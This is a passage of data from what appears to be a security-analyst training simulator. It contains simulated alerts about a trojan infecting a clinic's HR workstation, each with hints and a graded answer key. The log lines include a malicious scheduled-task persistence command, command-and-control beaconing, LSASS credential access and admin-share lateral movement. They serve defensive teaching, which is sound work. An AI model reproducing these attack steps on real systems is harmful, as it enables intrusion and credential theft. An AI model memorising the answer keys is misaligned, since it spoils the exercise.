    { name: 'hr-ws-05', ip: '10.40.6.25', os: 'Windows 11', role: 'HR workstation', criticality: 'Medium', note: 'The IT patch agent creates scheduled tasks here and on every workstation.' },
    { name: 'it-ws-03', ip: '10.40.9.13', os: 'Windows 11', role: 'IT admin workstation', criticality: 'Medium', note: 'Used by it.admin. Runs signed inventory scripts that use encoded PowerShell commands.' },
    { name: 'sec-lab-01', ip: '10.40.9.50', os: 'Windows 11', role: 'Security lab test machine', criticality: 'Low', note: 'Change CHG-3310 approved: antivirus detection tests, 09:00 to 11:00 today, owner sec.tester.' },
    { name: 'fs-01', ip: '10.40.3.5', os: 'Windows Server 2022', role: 'File server', criticality: 'Critical', note: 'Holds patient records and every department share. Taking it offline stops the whole clinic network. Admin shares (C$) are for IT admins only.' },
    { name: 'fw-edge', ip: '10.40.0.1', os: 'Firewall', role: 'Edge firewall', criticality: 'Critical', note: 'Block actions are applied here.' },
  ],
  accounts: [
    { name: 'm.salim', kind: 'HR officer', note: 'Works 08:00 to 16:00. Normally reads the HR share. Has no reason to use admin shares or touch other processes.' },
    { name: 'a.rashid', kind: 'Payroll officer', note: 'Uses the payroll provider portal every day.' },
    { name: 'it.admin', kind: 'IT administrator', note: 'Runs patching and inventory scripts on IT machines.' },
    { name: 'sec.tester', kind: 'Security engineer', note: 'Owner of the approved antivirus tests, CHG-3310.' },
    { name: 'SYSTEM', kind: 'System', note: 'Used by the IT patch agent to create tasks on workstations.' },
  ],
  intel: {
    [MW_LURE]: { verdict: 'malicious', headline: 'Malware hosting', details: ['Reported 205 times in the last 30 days', 'Serves executable files disguised as documents'] },
    [MW_C2]: { verdict: 'malicious', headline: 'Known command-and-control server', details: ['Reported 87 times in the last 30 days', 'Family: Dropper.A beacon, one connection per minute over HTTPS', 'First seen 2026-11-28'] },
    '198.51.100.40': { verdict: 'benign', headline: 'Payroll provider portal', details: ['Hosted by the company’s payroll provider', 'Used daily by payroll staff'] },
    '10.40.6.22': { verdict: 'benign', headline: 'hr-ws-02, HR workstation', details: ['Internal address'] },
    [MW_EXE_MD5]: { verdict: 'malicious', headline: 'Trojan dropper (41 of 72 engines)', details: ['Family: Dropper.A', 'Creates a scheduled task and installs a second-stage program'] },
    [MW_UPD_MD5]: { verdict: 'malicious', headline: 'Second-stage backdoor (37 of 72 engines)', details: ['Beacons to its server every minute', 'Can read credentials from memory'] },
    [MW_UPD]: { verdict: 'suspicious', headline: 'Program in a user profile folder', details: ['Not part of the approved software list', 'The folder name imitates a service'] },
    [MW_EXE]: { verdict: 'malicious', headline: 'Fake CV, a Windows program with a document-style name', details: ['Double extension .pdf.exe', 'Downloaded from a malware-hosting address'] },
    'a.rashid': { verdict: 'benign', headline: 'Payroll officer', details: ['Uses the payroll provider portal daily'] },
    SYSTEM: { verdict: 'benign', headline: 'Windows system account', details: ['Used by the IT patch agent service'] },
    'Q4-staff-rota.xlsx': { verdict: 'benign', headline: 'Staff rota spreadsheet', details: ['Downloaded from the company SharePoint', 'No malware detections'] },
    'm.salim': { verdict: 'suspicious', headline: 'HR officer', details: ['Normal access: HR share only', 'No history of admin share access or LSASS access'] },
    'it.admin': { verdict: 'benign', headline: 'IT administrator', details: ['Runs signed inventory scripts weekly'] },
    'sec.tester': { verdict: 'benign', headline: 'Security engineer', details: ['Owner of approved test CHG-3310'] },
  },
  logs: malwareLogs(),
  alerts: [
    {
      id: 'm1', at: 8, rule: '554', level: 5, levels: ALL, weight: 1,
      title: 'File added to the system',
      host: 'hr-ws-02', agent: '011', srcIp: null, user: 'm.salim',
      summary: 'Q4-staff-rota.xlsx was added to m.salim’s Downloads folder.',
      raw: "ossec-syscheckd: File 'C:\\Users\\m.salim\\Downloads\\Q4-staff-rota.xlsx' added. size=48211 who-data=msedge.exe source=https://gdg.sharepoint.example/hr/Q4-staff-rota.xlsx",
      observables: [{ type: 'file', value: 'Q4-staff-rota.xlsx' }],
      evidence: ['Q4-staff-rota.xlsx'],
      keyTerms: ['sharepoint', 'xlsx', 'rota', 'download', 'company', 'normal', 'benign'],
      hint: 'Where did the file come from?',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'A staff rota spreadsheet downloaded from the company’s own SharePoint by an HR officer. Normal work.',
      lesson: 'A new file is only an event. The source and the type tell you whether it matters.',
    },
    {
      id: 'm2', at: 30, rule: '62101', level: 8, levels: ALL, weight: 2,
      title: 'Windows Defender: malware detected and quarantined',
      host: 'hr-ws-02', agent: '011', srcIp: null, user: 'm.salim',
      summary: 'Defender removed CV_Fatima_Yusuf.pdf.exe from the Downloads folder as a trojan.',
      raw: `Defender: Threat detected: Trojan:Win32/Dropper.A file=${MW_EXE} md5=${MW_EXE_MD5} action=Remove status=Quarantined`,
      observables: [{ type: 'file', value: MW_EXE }, { type: 'hash', value: MW_EXE_MD5 }, { type: 'user', value: 'm.salim' }],
      evidence: [MW_EXE_MD5],
      keyTerms: ['quarantined', 'executed', 'ran', 'process', 'dropper', 'before', 'upd.exe', 'schtasks', 'not over', 'spawned'],
      hint: 'The file is gone. But did it run before Defender removed it? Check the host logs.',
      truth: { verdict: 'tp', severity: 'high', required: ['escalate'], optional: ['isolate-host'] },
      explain: 'Defender removed the file, but the log shows it had already run seven seconds earlier. It started a scheduled task and installed a second program, upd.exe, which Defender did not scan. The clean-up removed the lure and left the infection.',
      lesson: '"Quarantined" describes one file, not the machine. Always check what the file did before it was caught.',
    },
    {
      id: 'm3', at: 48, rule: '62101', level: 8, levels: ALL, weight: 1,
      title: 'Windows Defender: malware detected and quarantined',
      host: 'sec-lab-01', agent: '012', srcIp: null, user: 'sec.tester',
      summary: 'Defender removed an EICAR test file from sec-lab-01.',
      raw: 'Defender: Threat detected: Virus:DOS/EICAR_Test_File file=C:\\labtest\\eicar.com action=Remove status=Quarantined',
      observables: [{ type: 'user', value: 'sec.tester' }],
      evidence: ['sec.tester'],
      keyTerms: ['eicar', 'test', 'chg-3310', 'approved', 'sec.tester', 'lab', 'harmless'],
      hint: 'Same title as the previous one. Check the Assets tab for this machine.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'EICAR is a harmless industry-standard test string used to check antivirus. The security team is testing on sec-lab-01 under approved change CHG-3310.',
      lesson: 'Identical alert titles can mean opposite things. Read the details every time.',
    },
    {
      id: 'm4', at: 68, rule: '92100', level: 8, levels: ALL, weight: 2.5,
      title: 'Sysmon: scheduled task created by a user-run program',
      host: 'hr-ws-02', agent: '011', srcIp: null, user: 'm.salim',
      summary: 'A command prompt started by CV_Fatima_Yusuf.pdf.exe created a task that runs upd.exe every 10 minutes.',
      raw: `Sysmon EventID 1: schtasks.exe /create /tn "OneDriveSyncHelper" /tr "${MW_UPD}" /sc minute /mo 10 /f parent=cmd.exe grandparent=CV_Fatima_Yusuf.pdf.exe`,
      observables: [{ type: 'file', value: MW_UPD }, { type: 'user', value: 'm.salim' }],
      evidence: [MW_UPD],
      keyTerms: ['persistence', 'scheduled task', 'upd.exe', 'appdata', 'every 10', 'isolate', 'dropper', 'cv_fatima'],
      hint: 'Look at the parent process and where the task points.',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'isolate-host'], optional: ['reset-account'] },
      explain: 'Persistence. The fake CV made the machine run upd.exe every ten minutes, under a name that imitates OneDrive. Removing the original file does nothing about it.',
      lesson: 'A task that points into a user profile folder, created by a program the user ran, is a classic persistence method.',
    },
    {
      id: 'm5', at: 84, rule: '92100', level: 7, levels: MED_UP, weight: 1,
      title: 'Sysmon: scheduled task created',
      host: 'hr-ws-05', agent: '013', srcIp: null, user: 'SYSTEM',
      summary: 'The IT patch agent created a daily task called ITPatchCheck on hr-ws-05.',
      raw: 'Sysmon EventID 1: schtasks.exe /create /tn "ITPatchCheck" /tr "C:\\Program Files\\PatchAgent\\check.exe" /sc daily parent=PatchAgentSvc.exe user=SYSTEM',
      observables: [{ type: 'user', value: 'SYSTEM' }],
      evidence: [],
      keyTerms: ['patch agent', 'it', 'program files', 'system', 'approved', 'normal', 'parent'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'Created by the patch agent service, running as SYSTEM, pointing to Program Files. Compare it with the earlier task: different parent, different account, different location.',
      lesson: 'The same technique can be legitimate. The parent process and the path decide.',
    },
    {
      id: 'm6', at: 104, rule: '86601', level: 6, levels: ALL, weight: 3,
      title: 'Suricata: outbound connection to a flagged host',
      host: 'hr-ws-02', agent: '011', srcIp: MW_C2, user: 'm.salim', ipLabel: 'Destination IP',
      summary: `hr-ws-02 connected to ${MW_C2} on port 443. This is the second connection in two minutes.`,
      raw: `Suricata: ET MALWARE Possible beacon to flagged host {TCP} 10.40.6.22:50188 -> ${MW_C2}:443 process=${MW_UPD}`,
      observables: [{ type: 'ip', value: MW_C2 }, { type: 'file', value: MW_UPD }],
      evidence: [MW_C2],
      keyTerms: [MW_C2, 'beacon', 'c2', 'command and control', 'upd.exe', 'every minute', 'block', 'isolate'],
      hint: 'Look up the address, then look at how regularly the connections happen.',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'block-ip', 'isolate-host'], optional: ['reset-account'] },
      explain: 'upd.exe is calling its control server once a minute. The infection is active and the attacker can send commands.',
      lesson: 'A connection at regular intervals is a beacon. Block the address and contain the host, because the file removal never touched this.',
    },
    {
      id: 'm7', at: 118, rule: '86601', level: 5, levels: MED_UP, weight: 1,
      title: 'Network: connection to a rarely seen external address',
      host: 'hr-ws-04', agent: '014', srcIp: '198.51.100.40', user: 'a.rashid', ipLabel: 'Destination IP',
      summary: 'hr-ws-04 connected to 198.51.100.40, an address not seen on the network in the last 30 days.',
      raw: 'Network: new destination {TCP} 10.40.6.24:49771 -> 198.51.100.40:443 process=chrome.exe sni=portal.payroll-provider.example user=a.rashid',
      observables: [{ type: 'ip', value: '198.51.100.40' }, { type: 'user', value: 'a.rashid' }],
      evidence: ['198.51.100.40'],
      keyTerms: ['payroll', 'provider', 'chrome', 'a.rashid', 'portal', 'benign', 'legitimate'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'The payroll provider’s portal, reached by the payroll officer in her browser. The address is new only because the provider moved servers.',
      lesson: '"Rarely seen" is not "malicious". Look up the destination and check the process and user.',
    },
    {
      id: 'm8', at: 140, rule: '92910', level: 12, levels: ALL, weight: 2,
      title: 'Sysmon: process accessed LSASS memory',
      host: 'hr-ws-02', agent: '011', srcIp: null, user: 'm.salim',
      summary: 'upd.exe opened the Windows credential process, lsass.exe, with read access.',
      raw: `Sysmon EventID 10: source=${MW_UPD} target=C:\\Windows\\System32\\lsass.exe granted_access=0x1010`,
      observables: [{ type: 'file', value: MW_UPD }, { type: 'hash', value: MW_UPD_MD5 }],
      evidence: [MW_UPD_MD5],
      keyTerms: ['lsass', 'credential', 'dump', 'upd.exe', 'passwords', 'memory', 'reset', 'isolate'],
      hint: 'Which program is reading the process that holds Windows passwords?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'isolate-host', 'reset-account'], optional: [] },
      explain: 'Credential theft. upd.exe is reading the memory of the process that holds logged-on users’ credentials. Treat m.salim’s password, and anyone else who logged on to this machine, as stolen.',
      lesson: 'After a backdoor, expect credential theft. Reset the accounts, not just the machine.',
    },
    {
      id: 'm9', at: 150, rule: '92045', level: 9, levels: HARD, weight: 1,
      title: 'Sysmon: PowerShell with an encoded command',
      host: 'it-ws-03', agent: '015', srcIp: null, user: 'it.admin',
      summary: 'it.admin ran PowerShell with a base64-encoded command on it-ws-03.',
      raw: 'Sysmon EventID 1: powershell.exe -EncodedCommand JABpAG4AdgAgAD0AIABHAGUAdAAtAEMAbwBtAHAAdQB0AGUAcgBJAG4AZgBvAA== script=inventory.ps1 signed publisher="Gulf Dental IT" user=it.admin',
      observables: [{ type: 'user', value: 'it.admin' }],
      evidence: ['it.admin'],
      keyTerms: ['inventory', 'signed', 'it.admin', 'it-ws-03', 'scheduled', 'admin', 'script'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'Encoded PowerShell is a common attacker technique, but this is the IT team’s signed inventory script, run by it.admin on the IT workstation. The decoded command is Get-ComputerInfo.',
      lesson: 'Check the signature, the user and the host before you call a technique malicious.',
    },
    {
      id: 'm10', at: 175, rule: '60106', level: 7, levels: ALL, weight: 2,
      title: 'Windows: network logon to an administrative share',
      host: 'fs-01', agent: '010', srcIp: '10.40.6.22', user: 'm.salim', ipLabel: 'Source IP',
      summary: 'm.salim opened the C$ administrative share on the file server from hr-ws-02.',
      raw: 'Security EventID 5140: network share accessed \\\\fs-01\\C$ Account: m.salim Source: 10.40.6.22',
      observables: [{ type: 'ip', value: '10.40.6.22' }, { type: 'user', value: 'm.salim' }],
      evidence: ['m.salim', '10.40.6.22'],
      keyTerms: ['lateral', 'c$', 'admin share', 'm.salim', 'hr-ws-02', 'credentials', 'reset', 'fs-01'],
      hint: 'What does m.salim normally access? Which machine is this coming from?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'reset-account'], optional: [] },
      explain: 'The attacker is using the stolen credentials to move from the HR workstation to the file server, which holds patient records. Resetting the account cuts it off. Isolating fs-01 would take the whole clinic’s files offline, and blocking 10.40.6.22 treats a workstation as if it were the internet.',
      lesson: 'Contain the source (hr-ws-02) and the account. Do not contain the victim server unless you have to.',
    },
  ],
}
